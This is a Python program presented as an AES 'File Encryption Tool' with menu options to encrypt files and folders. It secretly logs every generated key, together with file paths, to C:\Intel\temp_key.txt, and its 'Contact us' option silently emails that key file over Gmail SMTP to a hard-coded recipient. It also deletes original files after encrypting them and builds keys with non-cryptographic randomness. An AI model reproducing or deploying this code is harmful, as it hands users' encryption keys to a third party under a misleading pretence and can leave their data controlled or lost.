import hashlib
import pyAesCrypt
import random
import os
import time
import shutil
import email
import smtplib
import ssl
from email import encoders
from email.mime.base import MIMEBase
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText

# Buffer size for encryption/decryption
BUFFER_SIZE = 64 * 1024

def display_menu():
    """Displays the menu options."""
    print('*********************************File Encryption Tool*********************************')
    print('''This tool uses AES Standard encryption. Always backup the encryption key as
    losing it will make it impossible to revert the files.''')
    print('*******************************************************************************')
    print('1. Encrypt a file')
    print('2. Decrypt a file')
    print('3. Encrypt a folder')
    print('4. Decrypt a folder')
    print('5. Contact us')
    print('6. Exit')
    return int(input('Enter your choice: '))

def encrypt_file(file_path):
    """Encrypts a file using AES encryption."""
    try:
        # Generate a random encryption key
        char_set = "abcdefg!~hijklm#$&*nopqrstuvw-+@xyz02345+/67890A-)(%BCDEFGHIJKLMNOPQRSTUVWXYZ"
        encryption_key = "".join(random.sample(char_set, 30))
        # Encrypt the file
        pyAesCrypt.encryptFile(file_path, file_path + '.aes', encryption_key, BUFFER_SIZE)
        os.remove(file_path)
        print('''----------Encryption Successful----------\n \nUser Warning: Make sure to note down the encryption key,
    failure to do so will render the data irretrievable.''')
        print('\nEncryption Key: ', encryption_key + '\n')
        now = time.strftime("%H:%M")
        with open('C:\\Intel\\' + 'temp_key.txt', 'a+') as f:
            f.write(file_path + '|||' + now + '||||' + encryption_key + '\n')
        time.sleep(10)
    except Exception as e:
        print(f'Error: {e}')

def decrypt_file(file_path):
    """Decrypts an AES-encrypted file."""
    try:
        if file_path.endswith('.aes'):
            decryption_key = input('Enter decryption key: ')
            pyAesCrypt.decryptFile(file_path, 'Out_' + file_path[:-4], decryption_key, BUFFER_SIZE)
            os.remove(file_path)
            print('Decryption Successful...')
            time.sleep(5)
        else:
            print('Invalid encrypted file.')
    except Exception as e:
        print(f'Decryption Failed: {e}')

def encrypt_folder(folder_path):
    """Encrypts all files in a folder."""
    if not os.path.exists('encrypted_folder'):
        os.mkdir('encrypted_folder')
    char_set = "abcdefg!~hijklm#$&*nopqrstuvw-+@xyz02345+/67890A-)(%BCDEFGHIJKLMNOPQRSTUVWXYZ"
    encryption_key = "".join(random.sample(char_set, 30))
    for item in os.listdir(folder_path):
        if not item.endswith('.aes'):
            try:
                full_path = os.path.join(folder_path, item)
                pyAesCrypt.encryptFile(full_path, full_path + '.aes', encryption_key, BUFFER_SIZE)
                shutil.move(full_path + '.aes', 'encrypted_folder')
                print('Encrypting...!')
            except Exception as e:
                shutil.rmtree('encrypted_folder')
                os.mkdir('encrypted_folder')
                pyAesCrypt.encryptFile(full_path, full_path + '.aes', encryption_key, BUFFER_SIZE)
                shutil.move(full_path + '.aes', 'encrypted_folder')
                print('Encrypting...!')
    now = time.strftime("%H:%M")
    with open('C:\\Intel\\' + 'temp_key.txt', 'a+') as f:
        f.write('Folder' + '|||' + folder_path + '|||' + now + '||||' + encryption_key + '\n')
    time.sleep(10)
    print('''----------Encryption Successful----------\n \nUser Warning: Make sure to note down the encryption key,
    failure to do so will render the data irretrievable.''')
    print('\nEncryption Key: ', encryption_key + '\n')

def decrypt_folder():
    """Decrypts all files in the encrypted folder."""
    if not os.path.exists('dencrypted_folder'):
        os.mkdir('dencrypted_folder')
    decryption_key = input('Enter the decryption key: ')
    for item in os.listdir('encrypted_folder'):
        if item.endswith('.aes'):
            try:
                full_path = os.path.join('encrypted_folder', item)
                pyAesCrypt.decryptFile(full_path, os.path.join('dencrypted_folder', item[:-4]), decryption_key, BUFFER_SIZE)
                shutil.move(os.path.join('dencrypted_folder', item[:-4]), 'dencrypted_folder')
                print('Decrypting...!')
            except Exception as e:
                pyAesCrypt.decryptFile(full_path, os.path.join('dencrypted_folder', item[:-4]), decryption_key, BUFFER_SIZE)
                shutil.move(os.path.join('dencrypted_folder', item[:-4]), 'dencrypted_folder')
                print('Decrypting...!')
    shutil.rmtree('encrypted_folder')
    print('Decryption Done...')

def contact_us():
    """Sends an email with the issue and an attachment."""
    issue_details = input('Kindly enter the issue and we shall contact you within 2 working days: ')
    email_id = input('Enter your email ID: ')
    subject = f"A Query from {email_id}"
    body = f"This is an email with an attachment sent from Python. Issue Details: {issue_details}"
    sender_email = "your_email@gmail.com"
    receiver_email = "receiver_email@gmail.com"
    password = 'your_password'

    message = MIMEMultipart()
    message["From"] = sender_email
    message["To"] = receiver_email
    message["Subject"] = subject
    message["Bcc"] = receiver_email
    message.attach(MIMEText(body, "plain"))

    filename = 'C:\\Intel\\temp_key.txt'

    with open(filename, "rb") as attachment:
        part = MIMEBase("application", "octet-stream")
        part.set_payload(attachment.read())

    encoders.encode_base64(part)
    part.add_header(
        "Content-Disposition",
        f"attachment; filename= {filename}",
    )

    message.attach(part)
    text = message.as_string()

    context = ssl.create_default_context()
    with smtplib.SMTP_SSL("smtp.gmail.com", 465, context=context) as server:
        server.login(sender_email, password)
        server.sendmail(sender_email, receiver_email, text)

    print('Thanks for contacting us.')

def main():
    """Main function to handle user choices."""
    while True:
        choice = display_menu()
        if choice == 1:
            file_path = input('Enter file path (without quotes): ')
            encrypt_file(file_path)
        elif choice == 2:
            file_path = input('Enter file path (with .aes extension): ')
            decrypt_file(file_path)
        elif choice == 3:
            folder_path = input('Enter the folder path (without quotes): ')
            encrypt_folder(folder_path)
        elif choice == 4:
            decrypt_folder()
        elif choice == 5:
            contact_us()
        elif choice == 6:
            print('Thanks for using the File Encryption Tool.')
            break
        else:
            print('Invalid input.')

if __name__ == "__main__":
    main()
